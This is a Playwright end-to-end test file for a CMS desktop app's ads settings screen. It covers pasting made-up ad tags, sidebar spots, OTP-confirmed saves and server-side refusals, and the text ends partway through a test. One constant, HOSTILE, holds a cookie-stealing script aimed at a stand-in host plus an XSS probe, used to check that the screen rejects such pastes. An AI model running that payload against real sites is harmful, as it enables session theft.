// The Ads screen, end to end, on this spec's OWN dev server with two websites (the first one and a "wildlife" one, each with its
// own made-up repository behind the fake GitHub). A first visit: paste ads, press Turn on, Save. An Adsterra ad, an Adcash banner
// that asks for its size, another platform's ad with its site check line; the drawing follows the amount; the sidebar's stepper
// and its spots agree on both screens; "I choose" starts from the automatic layout; removing an ad that is in use asks first; ONE
// Save asks for the authenticator OTP and the website's file then holds exactly the setting; a refused field lands in its part; a
// change made elsewhere is offered; the wildlife website has no past papers; leaving with changes asks; an admin is refused.
// The keys and hosts are made up. Every https request of the window is counted and stopped: the screen must never ask for an ad.
// Pictures go to E2E_SHOTS at 1440, 1100, 820 and 420 px wide, light and dark.
import { test, expect, type Page, type ElectronApplication } from '@playwright/test';
import { mkdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { launch, userDir } from './support/app';
import { signInApp } from './support/signin';
import { outboxOf } from './support/mail';
import { startDevServer, type DevServer } from './support/global-setup';
import { setupTeam, phoneCode, OWNER_EMAIL } from './support/owner';
import { checkContrast } from './support/contrast';

test.describe.configure({ mode: 'serial' });

const OWNER_PW = 'amber-kestrel-harbour-47';
const ADMIN_EMAIL = 'ada@dev.local';
const ADMIN_PW = 'willow-granite-comet-62';
const SHOTS = process.env.E2E_SHOTS;
const BIO =
  'Writes and checks guides on study, careers and small business for readers in Tanzania. Every fact is compared with an official source before it goes out.';
const WILD = { id: 'wildlife', name: 'Wildlife Universe', origin: 'https://www.wildlifeuniverse.org', kind: 'wildlife', ghOwner: 'dev-owner', ghRepo: 'dev-wildlife', ghBranch: 'main' };
const REAL_CONFIG = JSON.parse(readFileSync(fileURLToPath(new URL('../site/site.config.json', import.meta.url)), 'utf8'));

// ---------- made-up tags, in the shape the platforms give them ----------
const HOST = 'ads.example.com';
const key = (n: number) => `${n}`.repeat(32).slice(0, 32);
const banner = (k: string, w: number, h: number) =>
  `<script>\n  atOptions = {\n    'key' : '${k}',\n    'format' : 'iframe',\n    'height' : ${h},\n    'width' : ${w},\n    'params' : {}\n  };\n</script>\n<script data-cfasync="false" src="https://${HOST}/22/${k}"></script>`;
const ab = (k: string, width: number, height: number) => ({ network: 'adsterra', format: 'banner', key: k, host: HOST, path: `22/${k}`, width, height });
const A320 = ab(key(1), 320, 50), A728 = ab(key(2), 728, 90), A300 = ab(key(3), 300, 250);
const CASH_TAG = `<div>\n    <script type="text/javascript">\n        aclib.runBanner({\n            zoneId: '7654321',\n        });\n    </script>\n</div>`;
const C300 = { network: 'adcash', format: 'banner', zone: '7654321', width: 300, height: 250 };
const OTHER_TAG = `<script async type="application/javascript" src="https://a.example.net/ad-provider.js"></script>\n<ins class="eas6a97888e2" data-zoneid="5000000"></ins>\n<script>(AdProvider = window.AdProvider || []).push({"serve": {}});</script>`;
const O160 = { network: 'other', format: 'banner', name: 'Dev Ads', width: 160, height: 600, parts: [
  { el: 'script', src: 'https://a.example.net/ad-provider.js', attrs: { async: '', type: 'application/javascript' } },
  { el: 'ins', attrs: { class: 'eas6a97888e2', 'data-zoneid': '5000000' } },
  { el: 'push', list: 'AdProvider', value: { serve: {} } },
] };
const CHECK = '<meta name="devads-check" content="f3b1c2d4e5f60718293a4b5c">';
const POPUNDER = `<script data-cfasync="false" src="https://pop.example.com/1/${key(5)}"></script>`;
const HOSTILE = `${banner(key(9), 300, 250)}\n<script>fetch('https://evil.example/?c=' + document.cookie)</script><img src=x onerror=alert(1)>`;

const none = { phone: null, desktop: null };
const NO_UNITS = Object.fromEntries(['postTop', 'postText', 'postEnd', 'sideTop', 'sideMiddle', 'sideLow', 'sideEnd', 'homeTop', 'homeMid', 'listTop', 'listEnd', 'pageEnd', 'papersTop', 'papersEnd', 'legalEnd'].map((p) => [p, none]));
const ALL_OFF = {
  on: false, layout: 'auto', amount: 'balanced',
  pages: { post: false, home: false, listing: false, page: false, papers: false, legal: false },
  pool: [], units: NO_UNITS, side: { phone: ['middle'], desktop: ['top', 'end'] },
  auto: { socialBar: { on: false, tag: null }, popunder: { on: false, tag: null }, autotag: { on: false, tag: null }, other: { on: false, tag: null } },
  video: { on: false, tag: null, skipAfter: 5, everyMinutes: 10, perVisit: 3, minSeconds: 60 },
  verify: [],
};
/** Exactly what the first website's file must hold after the first save. */
const FIRST = {
  ...ALL_OFF, on: true, amount: 'balanced',
  pages: { post: true, home: true, listing: true, page: true, papers: true, legal: false },
  pool: [A320, A728, A300, C300, O160],
  side: { phone: ['middle', 'end'], desktop: ['top', 'end', 'low'] },
  verify: [{ name: 'devads-check', content: 'f3b1c2d4e5f60718293a4b5c' }],
};

let server: DevServer;
let team: Awaited<ReturnType<typeof setupTeam>>;
let app: ElectronApplication;
let win: Page;
const asked: string[] = []; // every address outside this computer the window asked for

type Commit = { headline: string; additions: { path: string; text?: string }[] };
const control = (site: 'mayobe' | 'wildlife', what: string) => `${server.url}${site === 'mayobe' ? '/__dev/github/' : '/__dev/sites/wildlife/'}${what}`;
const commitsOf = async (site: 'mayobe' | 'wildlife'): Promise<Commit[]> => (await (await fetch(control(site, 'commits'))).json()).commits;
/** Someone else changes the first website's settings file: another push, not a save of this app. */
async function elsewhere(config: unknown) {
  const r = await fetch(control('mayobe', 'move-head'), { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ files: { 'site.config.json': `${JSON.stringify(config, null, 2)}\n` } }) });
  expect(r.status, await r.text()).toBe(200);
}
const storedAds = async (site: 'mayobe' | 'wildlife') => JSON.parse((await commitsOf(site)).at(-1)!.additions[0].text!).ads;
const nav = (name: string, w = win) => w.getByRole('navigation', { name: 'Main' }).getByRole('button', { name, exact: true });
const trigger = (w = win) => w.getByTestId('site-switcher').getByRole('button', { name: /^Website: / });
const t = (id: string, w = win) => w.getByTestId(id);
const sw = (name: string) => win.getByRole('switch', { name, exact: true });
const drawn = (device: 'desktop' | 'phone', place = '') => t(`ads-drawing-${device}`).locator(`[data-place^="${place}"]`);
const pick = async (group: string, name: string | RegExp) => win.getByTestId(group).getByRole('radio', { name }).check();

async function size(width: number, height: number, a = app, w = win) {
  await w.waitForFunction(() => document.visibilityState === 'visible');
  await a.evaluate(({ BrowserWindow }, [x, y]) => {
    const b = BrowserWindow.getAllWindows()[0];
    b.setMinimumSize(0, 0); // the narrow pictures are smaller than the smallest window a person can make
    b.setContentSize(x, y);
  }, [width, height]);
  if (w.viewportSize()) await w.setViewportSize({ width, height }); // a picture gave the page a size of its own: that one counts then
  await expect.poll(() => w.evaluate(() => [innerWidth, innerHeight]), { message: 'the size of the window' }).toEqual([width, height]);
}
/** Opens a page from the menu (the drawer below 1100 px). */
async function go(name: string, heading = name, w = win) {
  const menu = w.getByRole('button', { name: 'Open menu' });
  if (await menu.isVisible()) await menu.click();
  await nav(name, w).click();
  await expect(w.getByRole('heading', { name: heading, level: 1, exact: true })).toBeVisible({ timeout: 20_000 });
}
async function work(name: 'Mayobe Bros' | 'Wildlife Universe', w = win) {
  await trigger(w).click();
  await w.getByRole('menuitemradio', { name: new RegExp(`^${name}`) }).click();
  await expect(w.getByTestId('site-said')).toHaveText(`Now working on ${name}.`);
}
/** Nothing is wider than the window, and no text of the page is cut off inside its own box. */
async function fits(what = '') {
  const wide = await win.evaluate(() => {
    const vw = window.innerWidth;
    return [...document.querySelectorAll<HTMLElement>('main *')]
      .filter((e) => e.getBoundingClientRect().right > vw + 0.5 && getComputedStyle(e).position !== 'fixed' && !e.closest('.visually-hidden'))
      .slice(0, 6)
      .map((e) => `${e.tagName.toLowerCase()}.${String(e.className).slice(0, 40)} right=${Math.round(e.getBoundingClientRect().right)} vw=${vw}`);
  });
  expect(wide, what).toEqual([]);
}
/** The whole page in one picture, at each width, light and dark; then 1440 x 900 and light again. */
async function pictures(name: string, widths = [1440, 1100, 820, 420]) {
  if (!SHOTS) return;
  mkdirSync(SHOTS, { recursive: true });
  for (const w of widths) {
    await size(w, 900);
    await win.setViewportSize({ width: w, height: 900 });
    const tall = await win.evaluate(() => {
      window.scrollTo(0, 0);
      return Math.max(document.documentElement.scrollHeight, ...[...document.querySelectorAll('main, .page')].map((e) => e.scrollHeight));
    });
    await win.setViewportSize({ width: w, height: Math.min(7000, tall + 120) });
    await fits(`${name} at ${w}`);
    for (const scheme of ['light', 'dark'] as const) {
      await win.emulateMedia({ colorScheme: scheme });
      await expect(win.locator('html')).toHaveAttribute('data-mode', scheme);
      await win.waitForTimeout(450);
      await win.screenshot({ path: join(SHOTS, `ads-${name}-${w}-${scheme}.png`) });
    }
  }
  await win.emulateMedia({ colorScheme: 'light' });
  await size(1440, 900);
  await win.setViewportSize({ width: 1440, height: 900 });
}
/** What the window shows now, without moving anything. */
async function picture(name: string) {
  if (!SHOTS) return;
  mkdirSync(SHOTS, { recursive: true });
  await win.waitForTimeout(400);
  await win.screenshot({ path: join(SHOTS, `ads-${name}.png`) });
}
const otpDialog = () => win.getByRole('dialog', { name: 'Confirm it is you' });
async function answerOtp() {
  const dlg = otpDialog();
  await expect(dlg).toBeVisible({ timeout: 20_000 });
  await dlg.getByLabel('Authenticator OTP').fill(await phoneCode(team.owner.secret, team.owner.clock));
  await dlg.getByRole('button', { name: 'Confirm', exact: true }).click();
  await expect(dlg).toHaveCount(0, { timeout: 20_000 });
}
/** Presses Save and answers the OTP question when it comes (an answer counts for a few minutes). */
async function save() {
  await t('ads-save').click();
  const saved = t('ads-state').filter({ hasText: 'Saved.' });
  await expect(saved.or(otpDialog())).toBeVisible({ timeout: 30_000 });
  if (await otpDialog().isVisible()) await answerOtp();
  await expect(saved).toHaveText('Saved. Readers see the change in a few minutes.', { timeout: 30_000 });
}
/** Pastes a tag in the open form and adds it. */
async function add(tag: string, name: string) {
  await t('ads-add-tag').fill(tag);
  await expect(t('ads-add-read')).toContainText(name);
  await t('ads-add-save').click();
  await expect(t('ads-add-said')).toContainText(`Added: ${name}.`);
}

test.beforeAll(async () => {
  test.setTimeout(240_000);
  server = await startDevServer(join(process.env.E2E_DIR!, 'cms-ads'), { DEV_SITES: JSON.stringify([WILD]) });
  await elsewhere({ ...REAL_CONFIG, ads: ALL_OFF }); // the website's own file holds the owner's ads by now: this spec starts from none
  team = await setupTeam(server, { password: OWNER_PW, name: 'Dev Owner', bio: BIO }, [{ email: ADMIN_EMAIL, name: 'Ada Lindqvist', role: 'admin', password: ADMIN_PW }]);
  app = await launch(userDir(), server.url);
  await app.context().route(/^https:\/\//, (r) => {
    asked.push(r.request().url());
    return r.abort();
  });
  win = await app.firstWindow();
  await expect(win.getByRole('heading', { name: 'Sign in' })).toBeVisible({ timeout: 20_000 });
  await size(1440, 900);
  await signInApp(win, OWNER_EMAIL, OWNER_PW, team.owner, outboxOf(server.dataDir), 'dashboard');
});

test.afterAll(async () => {
  await app?.close().catch(() => {});
  await server?.stop();
});

test('a first visit: ads are off, three steps say what to do, and nothing can be saved yet', async () => {
  test.setTimeout(180_000);
  await go('Ads');
  await expect(t('ads-line')).toHaveText('Off', { timeout: 20_000 });
  expect(await win.locator('main section h2').allInnerTexts()).toEqual(['Off', 'Your ads', 'Where ads stand', 'Sidebar ads', 'Pages with ads', 'Formats that appear by themselves', 'Video adverts']);
  await expect(t('ads-todo').getByRole('button')).toHaveText([/Add an ad/, /Turn on a kind of page/, /Turn ads on/]);
  // a step leads to its part, with the focus in the right place
  await t('ads-step-add').click();
  await expect(t('ads-add-tag')).toBeFocused();
  await t('ads-step-pages').click();
  await expect(win.getByRole('heading', { name: 'Pages with ads', exact: true })).toBeFocused();
  await t('ads-step-on').click();
  await expect(sw('Ads on Mayobe Bros')).toBeFocused();
  // the switches: all off, and a format without a tag cannot be turned on
  await expect(sw('Ads on Mayobe Bros')).not.toBeChecked();
  for (const name of ['Posts', 'Home page', 'Lists', 'Site pages', 'Past papers', 'Legal pages']) await expect(sw(`Ads on ${name}`)).not.toBeChecked();
  for (const name of ['Social Bar or In-Page Push', 'Popunder', 'Adcash AutoTag', 'Another platform’s page-wide tag', 'Video adverts']) await expect(sw(name)).toBeDisabled();
  // the recommended choices are the first ones
  await expect(win.getByRole('radio', { name: /^Automatic/ })).toBeChecked();
  await expect(win.getByRole('radio', { name: /^Balanced/ })).toBeChecked();
  const main = (await win.locator('main').innerText()).replace(/\s+/g, ' ');
  expect(main).toContain('ask each network to block adult and betting ads');
  expect(main).toContain('Never any ads: exam results pages, search, contact and the newsletter page.');
  expect(main).not.toMatch(/\bcodes?\b|\bsorry\b|\bplease\b|!/i);
  await expect(t('ads-save')).toBeDisabled();
  await expect(t('ads-state')).toHaveText('No changes yet');
  await expect(win.getByRole('alert')).toHaveCount(0);
  await checkContrast(win, 'main', 'Ads: a first visit');
  await pictures('empty');
});

test('ads are added once: Adsterra, an Adcash banner with its size, another platform with a site check line', async () => {
  test.setTimeout(180_000);
  await add(banner(key(1), 320, 50), 'Adsterra 320x50');
  await expect(t('ads-add-tag')).toHaveValue(''); // ready for the next one, and the pasted text is gone
  await expect(t('ads-add-tag')).toBeFocused();
  await expect(t('ads-missing')).toContainText('No ad fits the strip at the top of posts, home, lists and past papers on large displays. A 728x90 would.');

  // refused: a hostile paste, the same ad again, a tag of another part; each with its reason, and the list stays as it is
  await t('ads-add-tag').fill(HOSTILE);
  await expect(t('ads-add-reason')).toBeVisible();
  await expect(t('ads-add-tag')).toHaveAttribute('aria-invalid', 'true');
  await expect(t('ads-add-save')).toBeDisabled();
  expect(await t('ads-add-reason').innerText()).not.toMatch(/evil|alert|script>/);
  await t('ads-add-tag').fill(banner(key(1), 320, 50));
  await t('ads-add-save').click();
  await expect(t('ads-add-reason')).toHaveText('This ad is already in your list.');
  await t('ads-add-tag').fill(POPUNDER);
  await expect(t('ads-add-go')).toBeVisible();
  await expect(t('ads-row')).toHaveCount(1);

  await add(banner(key(2), 728, 90), 'Adsterra 728x90');
  await add(banner(key(3), 300, 250), 'Adsterra 300x250');

  // an Adcash banner's tag does not say its size
  await t('ads-add-tag').fill(CASH_TAG);
  await expect(t('ads-platform').getByRole('radio', { name: 'Adcash' })).toBeChecked(); // the tag says whose it is
  await expect(t('ads-add-read')).toContainText('Adcash banner, zone 7654321');
  await t('ads-add-save').click();
  await expect(t('ads-add')).toContainText('Choose the size.');
  await pick('ads-sizes', '300x250');
  await picture('adding-adcash-1440-light');
  await t('ads-add-save').click();
  await expect(t('ads-add-said')).toContainText('Added: Adcash 300x250.');

  // another platform: its name, its size, and the line it looks for on the website
  await pick('ads-platform', 'Another platform');
  await t('ads-add-tag').fill(OTHER_TAG);
  await pick('ads-sizes', '160x600');
  await t('ads-add-save').click();
  await expect(t('ads-add-name-error')).toHaveText('Write the name of the platform.');
  await expect(win.getByLabel('Name of the platform')).toBeFocused();
  await win.getByLabel('Name of the platform').fill('Dev Ads');
  await checkContrast(win, 'main', 'Ads: adding an ad of another platform');
  await t('ads-add-save').click();
  await expect(t('ads-add-said')).toContainText('Added: Dev Ads 160x600.');
  await t('ads-add-check').click();
  await win.getByLabel('Site check line', { exact: true }).fill('<meta name="robots" content="noindex1">');
  await win.getByRole('button', { name: 'Add this line' }).click();
  await expect(win.locator('#ads-check-e')).toBeVisible();
  await win.getByLabel('Site check line', { exact: true }).fill(CHECK);
  await win.getByRole('button', { name: 'Add this line' }).click();
  await expect(t('ads-checks')).toContainText('devads-check');

  await t('ads-add-done').click();
  await expect(t('ads-add')).toHaveCount(0);
  await expect(t('ads-add-open')).toBeFocused();
  await expect(t('ads-row')).toHaveCount(5);
  await expect(t('ads-row').nth(0)).toContainText(/320x50.*Adsterra …111111.*Ready for \d+ places.*phones/s);
  await expect(t('ads-row').nth(3)).toContainText(/300x250.*Adcash zone 7654321/s);
});

test('Turn on does the rest: the pages are on too, and the drawing shows what the website will do', async () => {
  test.setTimeout(180_000);
  await sw('Ads on Mayobe Bros').check();
  await expect(t('ads-line')).toHaveText('On after you save. 5 ads, Balanced, on posts, home, lists, site pages and past papers.');
  await expect(t('ads-first-on')).toContainText('Legal pages stay off.');
  await expect(t('ads-todo')).toHaveCount(0);
  await expect(sw('Ads on Posts')).toBeChecked();
  await expect(sw('Ads on Legal pages')).not.toBeChecked();

  // pages on with the main switch off: said beside the pages and beside Save, with the way out
  await expect(t('ads-still-off')).toHaveCount(0);
  await sw('Ads on Mayobe Bros').uncheck();
  await expect(t('ads-still-off')).toContainText('Ads are off for the whole website');
  await expect(t('ads-still-off-save')).toHaveText('Ads stay off for readers after this save.');
  await t('ads-still-off').scrollIntoViewIfNeeded();
  await picture('still-off-1440-light');
  await t('ads-still-off-turn').click();
  await expect(sw('Ads on Mayobe Bros')).toBeChecked();
  await expect(t('ads-still-off')).toHaveCount(0);
  await expect(t('ads-still-off-save')).toHaveCount(0);
  await expect(win.locator('#ads-pages-title')).toBeFocused();


  // the amount changes the drawing of the post, and Light has no strip at the top
  await expect(drawn('desktop', 'postText')).toHaveCount(4);
  await expect(drawn('desktop', 'postTop')).toHaveCount(1);
  await pick('ads-amount', /^Light/);
  await expect(drawn('desktop', 'postText')).toHaveCount(1);
  await expect(drawn('desktop', 'postTop')).toHaveCount(0);
  await expect(t('ads-line')).toContainText('Light');
  await pick('ads-amount', /^More/);
  await expect(drawn('phone', 'postText')).toHaveCount(5);
  await pick('ads-amount', /^Balanced/);
  await expect(t('ads-drawing-desktop').getByRole('img', { name: 'Strip above the text, large displays: Adsterra 728x90' })).toBeVisible();
  await expect(t('ads-drawing-phone').getByRole('img', { name: 'Strip above the text, phones: Adsterra 320x50' })).toBeVisible();
  // the two platforms take turns in the text
  await expect(drawn('desktop', 'postText')).toHaveText([/Adsterra|Adcash/, /Adsterra|Adcash/, /Adsterra|Adcash/, /Adsterra|Adcash/]);
  expect(new Set((await drawn('desktop', 'postText').allInnerTexts()).map((x) => (/Adcash/.test(x) ? 'Adcash' : 'Adsterra'))).size).toBe(2);
  // the other pages
  for (const [name, place] of [['Home page', 'homeMid'], ['Lists', 'listEnd'], ['Past papers', 'papersTop'], ['Site pages', 'pageEnd'], ['Posts', 'postEnd']] as const) {
    await pick('ads-pages-tabs', name);
    await expect(drawn('desktop', place).first()).toBeVisible();
  }
  await pick('ads-pages-tabs', 'Legal pages');
  await expect(t('ads-page-off')).toContainText('Ads are off on this kind of page.');
  await pick('ads-pages-tabs', 'Posts');
  // nothing pasted became a part of the page, and no ad was asked for
  expect(await win.locator('iframe, webview, main script, ins, [data-zoneid]').count()).toBe(0);
  expect(asked.filter((u) => /example\.(com|net)|adsterra|adcash|acscdn|youradexchange|evil/.test(u))).toEqual([]);
});

test('the sidebar: the stepper and the spots always agree, on large displays and on phones', async () => {
  test.setTimeout(180_000);
  const spot = (d: 'desktop' | 'phone', s: string) => t(`ads-spot-${d}-${s}`);
  const inSide = () => drawn('desktop', 'side');
  await expect(t('ads-side-desktop-count')).toHaveText('2');
  await expect(t('ads-side-desktop-line')).toHaveText('2 ads: top and end.');
  await expect(win.getByRole('button', { name: 'Sidebar, top spot, large displays, on' })).toBeVisible();
  await expect(win.getByRole('button', { name: 'Sidebar, middle spot, large displays, off' })).toBeVisible();
  await expect(inSide()).toHaveCount(2);
  // a spot pressed: the count and the drawing of the page follow
  await spot('desktop', 'low').click();
  await expect(win.getByRole('button', { name: 'Sidebar, low spot, large displays, on' })).toBeFocused();
  await expect(t('ads-side-desktop-count')).toHaveText('3');
  await expect(inSide()).toHaveCount(3);
  // the stepper: up to four, then no further; down again to none
  await t('ads-side-desktop-more').click();
  await expect(t('ads-side-desktop-line')).toHaveText('4 ads: top, middle, low and end.');
  await expect(t('ads-side-desktop-more')).toHaveAttribute('aria-disabled', 'true');
  await expect(t('ads-side-desktop-more')).toBeFocused(); // still focusable, so the keyboard does not lose its place
  await win.keyboard.press('Enter');
  await expect(t('ads-side-desktop-count')).toHaveText('4');
  for (const n of ['3', '2', '1', '0']) {
    await t('ads-side-desktop-less').click();
    await expect(t('ads-side-desktop-count')).toHaveText(n);
    await expect(t('ads-side-desktop').getByRole('button', { name: /, on$/ })).toHaveCount(Number(n));
  }
  await expect(t('ads-side-desktop-line')).toHaveText('No ads in the sidebar.');
  await expect(t('ads-side-desktop-less')).toHaveAttribute('aria-disabled', 'true');
  // the phones' half did not move; with the keyboard now
  await expect(t('ads-side-phone-line')).toHaveText('1 ad: middle.');
  await t('ads-side-phone-more').focus();
  await win.keyboard.press('Enter');
  await expect(t('ads-side-phone-line')).toHaveText('2 ads: middle and end.');
  await expect(drawn('phone', 'side')).toHaveCount(2);
  await spot('phone', 'middle').focus();
  await win.keyboard.press('Space');
  await expect(t('ads-side-phone-line')).toHaveText('1 ad: end.');
  await win.keyboard.press('Space');
  await expect(t('ads-side-phone-line')).toHaveText('2 ads: middle and end.');
  for (const s of ['top', 'end', 'low']) await spot('desktop', s).click();
  await expect(t('ads-side-desktop-line')).toHaveText('3 ads: top, low and end.');
  await checkContrast(win, 'main', 'Ads: five ads, changes not saved');
  await pictures('five');
});

test('Save asks for the authenticator OTP, then the website holds exactly this setting', async () => {
  test.setTimeout(180_000);
  const before = (await commitsOf('mayobe')).length;
  await t('ads-save').click();
  await expect(otpDialog()).toBeVisible({ timeout: 20_000 });
  expect(await commitsOf('mayobe')).toHaveLength(before); // nothing is written before the OTP
  await win.keyboard.press('Escape');
  await expect(otpDialog()).toHaveCount(0);
  await expect(t('ads-failure')).toContainText('authenticator OTP');
  expect(await commitsOf('mayobe')).toHaveLength(before);
  await t('ads-save').click();
  await answerOtp();
  await expect(t('ads-state')).toHaveText('Saved. Readers see the change in a few minutes.', { timeout: 30_000 });
  await expect(win.getByTestId('build-status')).toBeVisible();
  await expect(t('ads-line')).toHaveText('On. 5 ads, Balanced, on posts, home, lists, site pages and past papers.');
  await expect(t('ads-row').first()).toContainText(/In \d+ places/);

  const list = await commitsOf('mayobe');
  expect(list).toHaveLength(before + 1); // one save, one commit
  expect(list.at(-1)!.headline).toBe('Settings: Advertisements');
  expect(list.at(-1)!.additions.map((a) => a.path)).toEqual(['site.config.json']);
  const cfg = JSON.parse(list.at(-1)!.additions[0].text!);
  expect(cfg.ads).toEqual(FIRST);
  expect(JSON.stringify(cfg.ads)).not.toMatch(/[<>]|atOptions|aclib/); // fields only, nothing of the pasted text
  expect({ ...cfg, ads: null }).toEqual({ ...REAL_CONFIG, ads: null }); // no other key moved
  await t('ads-progress-go').click();
  await picture('saved-1440-light');
});

test('"I choose" starts from the automatic layout, and one place can be changed', async () => {
  test.setTimeout(180_000);
  const names = () => win.locator('[data-testid="ads-place"][data-place$="-0"]').evaluateAll((all) => all.map((e) => e.getAttribute('aria-label')!.replace(/, 1 of \d+/, '')));
  const auto = await names();
  await win.getByRole('radio', { name: /^I choose/ }).check();
  await expect(t('ads-line')).toContainText('5 ads, placed by you');
  expect(await names()).toEqual(auto); // nothing moved
  // the places are buttons now; one press offers the ads that fit
  const place = win.getByRole('button', { name: /^In the text, 1 of 4, phones:/ });
  await place.focus();
  await win.keyboard.press('Enter');
  const dlg = win.getByRole('dialog', { name: 'In the text' });
  await expect(dlg).toContainText('On phones. The same ad stands in every one of these places.');
  await expect(dlg.getByTestId('ads-choice').getByRole('button')).toHaveText([/Adsterra 320x50/, /Adsterra 300x250/, /Adcash 300x250/, /No ad here/]);
  await expect(dlg.locator('[aria-current="true"]')).toBeFocused();
  await checkContrast(win, 'dialog[open]', 'Ads: the choice for a place');
  await picture('choice-1440-light');
  await dlg.getByRole('button', { name: /Adsterra 320x50/ }).click();
  await expect(dlg).toHaveCount(0);
  await expect(place).toHaveAccessibleName(/Adsterra 320x50$/);
  await expect(place).toBeFocused();
  await expect(drawn('phone', 'postText')).toHaveText(Array.from({ length: 4 }, () => /320x50/));
  await win.getByRole('button', { name: /^After the text, large displays:/ }).click();
  await win.getByRole('dialog', { name: 'After the text' }).getByRole('button', { name: 'No ad here' }).click();
  await expect(win.getByRole('button', { name: 'After the text, large displays: no ad' })).toBeVisible();
  await checkContrast(win, 'main', 'Ads: I choose');
  await pictures('choose');
});

test('"Replace tag" gives an ad its new tag in the same spot and the same places', async () => {
  test.setTimeout(180_000);
  const at = await t('ads-row').filter({ hasText: '…333333' }).evaluate((e) => [...e.parentElement!.children].indexOf(e));
  const row = t('ads-row').nth(at);
  const button = row.getByRole('button', { name: 'Replace tag: Adsterra 300x250, …333333' });
  await button.click();
  await expect(t('ads-replace-tag')).toBeFocused();
  await t('ads-replace-tag').fill(banner(key(7), 728, 90));
  await expect(t('ads-replace-reason')).toHaveText('This tag is for a 728x90, and the ad you are replacing is a 300x250. Add it as a new ad instead.');
  await expect(t('ads-replace-save')).toBeDisabled();
  await t('ads-replace-tag').fill(HOSTILE);
  await expect(t('ads-replace-save')).toBeDisabled();
  await win.keyboard.press('Escape');
  await expect(t('ads-replace-box')).toHaveCount(0);
  await expect(button).toBeFocused();
  await button.click();
  await expect(t('ads-replace-tag')).toHaveValue('');
  await t('ads-replace-tag').fill(banner(key(7), 300, 250));
  await expect(t('ads-replace-read')).toContainText('Adsterra 300x250');
  await checkContrast(win, 'main', 'Ads: replacing a tag');
  await pictures('replace');
  await t('ads-replace-save').click();
  await expect(t('ads-row')).toHaveCount(5);
  await expect(row).toContainText('…777777');
  await expect(row.getByRole('button', { name: /^Replace tag/ })).toBeFocused();
  await expect(t('ads-pool-said')).toHaveText('Replaced: Adsterra 300x250, …777777.');
  await save();
  const now = JSON.stringify(await storedAds('mayobe'));
  expect(now).toContain(key(7));
  expect(now).not.toContain(key(3));
  // and back, for the tests after this one
  await row.getByRole('button', { name: /^Replace tag/ }).click();
  await t('ads-replace-tag').fill(banner(key(3), 300, 250));
  await t('ads-replace-save').click();
  await expect(row).toContainText('…333333');
  await save();
});

test('removing an ad in use asks first, and it leaves the places that used it', async () => {
  test.setTimeout(180_000);
  const row = t('ads-row').filter({ hasText: '…111111' });
  await row.getByRole('button', { name: /^Remove/ }).click();
  const ask = win.getByRole('dialog', { name: 'Remove Adsterra 320x50?' });
  await expect(ask).toContainText(/It stands in \d+ places\. Those places become empty until you choose another ad\./);
  await checkContrast(win, 'dialog[open]', 'Ads: removing an ad in use');
  await ask.getByRole('button', { name: 'Cancel' }).click();
  await expect(t('ads-row')).toHaveCount(5);
  await row.getByRole('button', { name: /^Remove/ }).click();
  await ask.getByRole('button', { name: 'Remove', exact: true }).click();
  await expect(t('ads-row')).toHaveCount(4);
  await expect(win.getByRole('button', { name: 'In the text, 1 of 4, phones: no ad' })).toBeVisible();
  await save();
  const now = await storedAds('mayobe');
  expect(now.layout).toBe('manual');
  expect(now.pool).toEqual([A728, A300, C300, O160]);
  expect(JSON.stringify(now.units)).not.toContain(key(1));
  expect(now.units.postText).toEqual({ phone: null, desktop: expect.objectContaining({ width: 300, height: 250 }) });
  expect(now.units.postEnd.desktop).toBeNull();
  // the last word is the owner's: back to Automatic, and every place is filled again
  await win.getByRole('radio', { name: /^Automatic/ }).check();
  await expect(drawn('phone', 'postText').first()).toContainText('300x250');
});

test('a format by itself and the video adverts take their own tags; a wrong number stops the save', async () => {
  test.setTimeout(180_000);
  const pop = t('ads-format-popunder');
  await expect(pop).toContainText('Readers dislike it, and AdSense refuses a website that uses it.');
  await pop.getByRole('button', { name: /^Add its tag/ }).click();
  await pop.getByLabel(/^Tag/).fill(banner(key(3), 300, 250));
  await expect(t('ads-auto-popunder-reason')).toHaveText('This is a banner. It belongs under “Your ads”.');
  await pop.getByLabel(/^Tag/).fill(POPUNDER);
  await expect(pop).toContainText('Adsterra Popunder');
  await expect(sw('Popunder')).not.toBeChecked(); // a tag alone turns nothing on
  await sw('Popunder').check();
  await expect(t('ads-line')).toContainText('Also on: Popunder.');
  await sw('Popunder').uncheck();

  await t('ads-video-tag').getByRole('button', { name: /^Add the address/ }).click();
  await t('ads-video-tag').getByLabel(/^Video advert address/).fill('https://youradexchange.com/video/select.php?r=7654321');
  await expect(t('ads-video-tag')).toContainText('zone 7654321');
  await sw('Video adverts').check();
  await win.getByLabel('Skip after').fill('99');
  await expect(win.getByLabel('Skip after')).toHaveAttribute('aria-invalid', 'true');
  const before = (await commitsOf('mayobe')).length;
  await t('ads-save').click();
  await expect(t('ads-failure')).toContainText('Some values need fixing.');
  expect(await commitsOf('mayobe')).toHaveLength(before);
  await t('ads-show-bad').click();
  await expect(win.getByRole('heading', { name: 'Video adverts', exact: true })).toBeFocused();
  await win.getByLabel('Skip after').fill('6');
  await expect(t('ads-failure')).toHaveCount(0);
  await save();
  const now = await storedAds('mayobe');
  expect(now.auto.popunder).toEqual({ on: false, tag: { network: 'adsterra', format: 'popunder', host: 'pop.example.com', path: `1/${key(5)}` } });
  expect(now.video).toEqual({ on: true, tag: { network: 'adcash', format: 'vast', zone: '7654321' }, skipAfter: 6, everyMinutes: 10, perVisit: 3, minSeconds: 60 });
});

test('a value the server refuses is marked in its part', async () => {
  // the screen runs the server's own checks first, so the refusal is made here: the next save is answered like the server does
  await app.evaluate(({ net }) => {
    const real = net.fetch.bind(net);
    net.fetch = (async (url: string, init?: RequestInit) => {
      if (init?.method !== 'PUT' || !String(url).includes('/settings/ads')) return real(url, init);
      net.fetch = real as typeof net.fetch;
      return new Response(JSON.stringify({ error: 'invalid', fields: { 'ads.side.desktop': 'must be a list of spots', 'ads.pool.1': 'the host is not a public web address' } }), { status: 422, headers: { 'content-type': 'application/json' } });
    }) as typeof net.fetch;
  });
  await sw('Ads on Legal pages').check();
  await t('ads-save').click();
  await expect(t('ads-failure')).toContainText('Some values need fixing. They are marked in their part.');
  await expect(t('ads-side-errors')).toHaveText('Large displays: Must be a list of spots.');
  await expect(t('ads-pool-errors')).toHaveText('Adsterra 300x250: The host is not a public web address.');
  await t('ads-show-bad').click();
  await expect(win.getByRole('heading', { name: 'Your ads', exact: true })).toBeFocused();
